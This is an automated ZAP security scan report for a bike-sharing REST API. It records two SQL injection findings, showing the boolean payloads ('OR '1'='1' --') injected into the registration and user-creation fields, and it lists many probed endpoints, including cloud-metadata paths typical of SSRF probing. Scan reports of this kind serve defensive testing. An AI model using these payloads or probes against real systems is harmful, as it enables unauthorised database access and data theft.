# ZAP Scanning Report

ZAP by [Checkmarx](https://checkmarx.com/).


## Summary of Alerts

| Risk Level | Number of Alerts |
| --- | --- |
| High | 1 |
| Medium | 0 |
| Low | 3 |
| Informational | 3 |




## Insights

| Level | Reason | Site | Description | Statistic |
| --- | --- | --- | --- | --- |
| Medium | Exceeded High | http://frontend | Percentage of responses with status code 4xx | 99 % |
| Info | Informational | http://frontend | Percentage of responses with status code 2xx | 1 % |
| Info | Informational | http://frontend | Percentage of responses with status code 5xx | 2 % |
| Info | Informational | http://frontend | Percentage of endpoints with content type application/json | 3 % |
| Info | Informational | http://frontend | Percentage of endpoints with content type application/problem+json | 94 % |
| Info | Informational | http://frontend | Percentage of endpoints with content type text/html | 1 % |
| Info | Informational | http://frontend | Percentage of endpoints with method DELETE | 2 % |
| Info | Informational | http://frontend | Percentage of endpoints with method GET | 54 % |
| Info | Informational | http://frontend | Percentage of endpoints with method PATCH | 2 % |
| Info | Informational | http://frontend | Percentage of endpoints with method POST | 38 % |
| Info | Informational | http://frontend | Percentage of endpoints with method PUT | 2 % |
| Info | Informational | http://frontend | Count of total endpoints | 596    |
| Info | Informational | http://frontend | Percentage of slow responses | 2 % |







## Alerts

| Name | Risk Level | Number of Instances |
| --- | --- | --- |
| SQL Injection | High | 2 |
| A Server Error response code was returned by the server | Low | 1 |
| Timestamp Disclosure - Unix | Low | 1 |
| Unexpected Content-Type was returned | Low | 12 |
| A Client Error response code was returned by the server | Informational | 629 |
| Authentication Request Identified | Informational | 2 |
| Non-Storable Content | Informational | Systemic |




## Alert Detail



### [ SQL Injection ](https://www.zaproxy.org/docs/alerts/40018/)



##### High (Medium)

### Description

SQL injection may be possible.

* URL: http://frontend/api/auth/register
  * Node Name: `http://frontend/api/auth/register ()({nombre,apellido,email,password,dni,telefono})`
  * Method: `POST`
  * Parameter: `dni`
  * Attack: `John Doe' OR '1'='1' -- `
  * Evidence: ``
  * Other Info: `The page results were successfully manipulated using the boolean conditions [John Doe' AND '1'='1' -- ] and [John Doe' OR '1'='1' -- ]
The parameter value being modified was stripped from the HTML output for the purposes of the comparison.
Data was NOT returned for the original parameter.
The vulnerability was detected by successfully retrieving more data than originally returned, by manipulating the parameter.`
* URL: http://frontend/api/usuarios
  * Node Name: `http://frontend/api/usuarios ()({nombre,apellido,email,password,dni,telefono,rol})`
  * Method: `POST`
  * Parameter: `email`
  * Attack: `zaproxy@example.com" OR "1"="1" -- `
  * Evidence: ``
  * Other Info: `The page results were successfully manipulated using the boolean conditions [zaproxy@example.com" AND "1"="1" -- ] and [zaproxy@example.com" OR "1"="1" -- ]
The parameter value being modified was stripped from the HTML output for the purposes of the comparison.
Data was NOT returned for the original parameter.
The vulnerability was detected by successfully retrieving more data than originally returned, by manipulating the parameter.`


Instances: 2

### Solution

Do not trust client side input, even if there is client side validation in place.
In general, type check all data on the server side.
If the application uses JDBC, use PreparedStatement or CallableStatement, with parameters passed by '?'
If the application uses ASP, use ADO Command Objects with strong type checking and parameterized queries.
If database Stored Procedures can be used, use them.
Do *not* concatenate strings into queries in the stored procedure, or use 'exec', 'exec immediate', or equivalent functionality!
Do not create dynamic SQL queries using simple string concatenation.
Escape all data received from the client.
Apply an 'allow list' of allowed characters, or a 'deny list' of disallowed characters in user input.
Apply the principle of least privilege by using the least privileged database user possible.
In particular, avoid using the 'sa' or 'db-owner' database users. This does not eliminate SQL injection, but minimizes its impact.
Grant the minimum database access that is necessary for the application.

### Reference


* [ https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html ](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)


#### CWE Id: [ 89 ](https://cwe.mitre.org/data/definitions/89.html)


#### WASC Id: 19

#### Source ID: 1

### [ A Server Error response code was returned by the server ](https://www.zaproxy.org/docs/alerts/100000/)



##### Low (High)

### Description

A response code of 503 was returned by the server.
This may indicate that the application is failing to handle unexpected input correctly.
Raised by the 'Alert on HTTP Response Code Error' script

* URL: http://frontend/api/pagos/10/checkout
  * Node Name: `http://frontend/api/pagos/10/checkout`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `503`
  * Other Info: ``


Instances: 1

### Solution



### Reference



#### CWE Id: [ 388 ](https://cwe.mitre.org/data/definitions/388.html)


#### WASC Id: 20

#### Source ID: 4

### [ Timestamp Disclosure - Unix ](https://www.zaproxy.org/docs/alerts/10096/)



##### Low (Low)

### Description

A timestamp was disclosed by the application/web server. - Unix

* URL: http://frontend/api/auth/me
  * Node Name: `http://frontend/api/auth/me`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `1796601850`
  * Other Info: `1796601850, which evaluates to: 2026-12-07 00:04:10.`


Instances: 1

### Solution

Manually confirm that the timestamp data is not sensitive, and that the data cannot be aggregated to disclose exploitable patterns.

### Reference


* [ https://cwe.mitre.org/data/definitions/200.html ](https://cwe.mitre.org/data/definitions/200.html)


#### CWE Id: [ 497 ](https://cwe.mitre.org/data/definitions/497.html)


#### WASC Id: 13

#### Source ID: 3

### [ Unexpected Content-Type was returned ](https://www.zaproxy.org/docs/alerts/100001/)



##### Low (High)

### Description

A Content-Type of text/html was returned by the server.
This is not one of the types expected to be returned by an API.
Raised by the 'Alert on Unexpected Content Types' script

* URL: http://frontend
  * Node Name: `http://frontend`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/
  * Node Name: `http://frontend/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/723498758324601528
  * Node Name: `http://frontend/723498758324601528`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/8658424322812530359
  * Node Name: `http://frontend/8658424322812530359`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/api
  * Node Name: `http://frontend/api`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/computeMetadata/v1/
  * Node Name: `http://frontend/computeMetadata/v1/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/latest/meta-data/
  * Node Name: `http://frontend/latest/meta-data/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/metadata/instance
  * Node Name: `http://frontend/metadata/instance ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/metadata/v1
  * Node Name: `http://frontend/metadata/v1 ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/opc/v1/instance/
  * Node Name: `http://frontend/opc/v1/instance/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/opc/v2/instance/
  * Node Name: `http://frontend/opc/v2/instance/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/openstack/latest/meta_data.json
  * Node Name: `http://frontend/openstack/latest/meta_data.json ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``


Instances: 12

### Solution



### Reference




#### Source ID: 4

### [ A Client Error response code was returned by the server ](https://www.zaproxy.org/docs/alerts/100000/)



##### Informational (High)

### Description

A response code of 403 was returned by the server.
This may indicate that the application is failing to handle unexpected input correctly.
Raised by the 'Alert on HTTP Response Code Error' script

* URL: http://frontend/api/almacenes/10
  * Node Name: `http://frontend/api/almacenes/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/almacenes/10/
  * Node Name: `http://frontend/api/almacenes/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10
  * Node Name: `http://frontend/api/bicicletas/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/
  * Node Name: `http://frontend/api/bicicletas/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10
  * Node Name: `http://frontend/api/estaciones/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/
  * Node Name: `http://frontend/api/estaciones/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/10
  * Node Name: `http://frontend/api/membresias/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/
  * Node Name: `http://frontend/api/membresias/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/suscripciones/10
  * Node Name: `http://frontend/api/suscripciones/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/suscripciones/10/
  * Node Name: `http://frontend/api/suscripciones/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10
  * Node Name: `http://frontend/api/usuarios/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/
  * Node Name: `http://frontend/api/usuarios/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/
  * Node Name: `http://frontend/api/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/7366161990413900607
  * Node Name: `http://frontend/api/7366161990413900607`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin
  * Node Name: `http://frontend/api/admin`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/
  * Node Name: `http://frontend/api/admin/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/2657781831183417508
  * Node Name: `http://frontend/api/admin/2657781831183417508`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones
  * Node Name: `http://frontend/api/admin/acciones`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/
  * Node Name: `http://frontend/api/admin/acciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/6453355570957212996
  * Node Name: `http://frontend/api/admin/acciones/6453355570957212996`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes
  * Node Name: `http://frontend/api/admin/acciones/anclajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/
  * Node Name: `http://frontend/api/admin/acciones/anclajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/5246468547506564076
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/5246468547506564076`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/actuator/health
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/actuator/health`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/4901408786102309075
  * Node Name: `http://frontend/api/admin/acciones/anclajes/4901408786102309075`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos
  * Node Name: `http://frontend/api/admin/acciones/pagos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/
  * Node Name: `http://frontend/api/admin/acciones/pagos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10
  * Node Name: `http://frontend/api/admin/acciones/pagos/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10/
  * Node Name: `http://frontend/api/admin/acciones/pagos/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10/9155322202804636280
  * Node Name: `http://frontend/api/admin/acciones/pagos/10/9155322202804636280`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/6615388510043163502
  * Node Name: `http://frontend/api/admin/acciones/pagos/6615388510043163502`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes
  * Node Name: `http://frontend/api/admin/acciones/strikes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/
  * Node Name: `http://frontend/api/admin/acciones/strikes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10
  * Node Name: `http://frontend/api/admin/acciones/strikes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10/
  * Node Name: `http://frontend/api/admin/acciones/strikes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10/1564498185071158252
  * Node Name: `http://frontend/api/admin/acciones/strikes/10/1564498185071158252`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/115646052007068935
  * Node Name: `http://frontend/api/admin/acciones/strikes/115646052007068935`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios
  * Node Name: `http://frontend/api/admin/acciones/usuarios`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/
  * Node Name: `http://frontend/api/admin/acciones/usuarios/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10/
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10/8820121815170347646
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10/8820121815170347646`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/3898460841326952848
  * Node Name: `http://frontend/api/admin/acciones/usuarios/3898460841326952848`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes
  * Node Name: `http://frontend/api/admin/acciones/viajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/
  * Node Name: `http://frontend/api/admin/acciones/viajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10
  * Node Name: `http://frontend/api/admin/acciones/viajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10/
  * Node Name: `http://frontend/api/admin/acciones/viajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10/8518568972375222010
  * Node Name: `http://frontend/api/admin/acciones/viajes/10/8518568972375222010`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/7237580227678007693
  * Node Name: `http://frontend/api/admin/acciones/viajes/7237580227678007693`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/auditoria%3Fentidad=entidad&accion=accion&entidadId=http%253A%252F%252Fwww.google.com%252F&q=q&pagina=0&tamano=50
  * Node Name: `http://frontend/api/admin/auditoria (accion,entidad,entidadId,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/auditoria%3Fentidad=entidad&accion=accion&entidadId=10&q=q&pagina=0&tamano=50
  * Node Name: `http://frontend/api/admin/auditoria (accion,entidad,entidadId,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/auditoria/
  * Node Name: `http://frontend/api/admin/auditoria/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/buscar%3Fq=q
  * Node Name: `http://frontend/api/admin/buscar (q)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/buscar/
  * Node Name: `http://frontend/api/admin/buscar/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones
  * Node Name: `http://frontend/api/admin/cupones`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/
  * Node Name: `http://frontend/api/admin/cupones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10
  * Node Name: `http://frontend/api/admin/cupones/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/
  * Node Name: `http://frontend/api/admin/cupones/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/42570709034133089
  * Node Name: `http://frontend/api/admin/cupones/10/42570709034133089`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/5975311041019553733
  * Node Name: `http://frontend/api/admin/cupones/5975311041019553733`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/api/admin/datos
  * Node Name: `http://frontend/api/admin/datos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/
  * Node Name: `http://frontend/api/admin/datos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/705352170279793520
  * Node Name: `http://frontend/api/admin/datos/705352170279793520`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/suscripciones%3Festado=http%253A%252F%252Fwww.google.com%252F&q=q&pagina=0&tamano=25
  * Node Name: `http://frontend/api/admin/datos/suscripciones (estado,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/suscripciones%3Festado=ACTIVA&q=q&pagina=0&tamano=25
  * Node Name: `http://frontend/api/admin/datos/suscripciones (estado,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/suscripciones/
  * Node Name: `http://frontend/api/admin/datos/suscripciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/viajes%3FenCurso=true&excedio=true&q=q&desde=desde&hasta=hasta&pagina=0&tamano=25
  * Node Name: `http://frontend/api/admin/datos/viajes (desde,enCurso,excedio,hasta,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/viajes/
  * Node Name: `http://frontend/api/admin/datos/viajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas
  * Node Name: `http://frontend/api/admin/fichas`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/
  * Node Name: `http://frontend/api/admin/fichas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/3040814609408950082
  * Node Name: `http://frontend/api/admin/fichas/3040814609408950082`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/bicicletas
  * Node Name: `http://frontend/api/admin/fichas/bicicletas`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/bicicletas/
  * Node Name: `http://frontend/api/admin/fichas/bicicletas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/bicicletas/10
  * Node Name: `http://frontend/api/admin/fichas/bicicletas/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/bicicletas/10/
  * Node Name: `http://frontend/api/admin/fichas/bicicletas/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/bicicletas/3483228198400684812
  * Node Name: `http://frontend/api/admin/fichas/bicicletas/3483228198400684812`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/usuarios
  * Node Name: `http://frontend/api/admin/fichas/usuarios`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/usuarios/
  * Node Name: `http://frontend/api/admin/fichas/usuarios/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/usuarios/10
  * Node Name: `http://frontend/api/admin/fichas/usuarios/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/usuarios/10/
  * Node Name: `http://frontend/api/admin/fichas/usuarios/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/usuarios/5905318517751428870
  * Node Name: `http://frontend/api/admin/fichas/usuarios/5905318517751428870`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota
  * Node Name: `http://frontend/api/admin/flota`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/
  * Node Name: `http://frontend/api/admin/flota/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/4164323512986949856
  * Node Name: `http://frontend/api/admin/flota/4164323512986949856`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias
  * Node Name: `http://frontend/api/admin/flota/inconsistencias`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/7265038444829077671
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/7265038444829077671`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/10
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/10/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/10/7144476538973779348
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/10/7144476538973779348`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/3319146772301008169
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/3319146772301008169`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/10
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/10/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/10/9091432545877095904
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/10/9091432545877095904`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/7132974218389359865
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/7132974218389359865`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
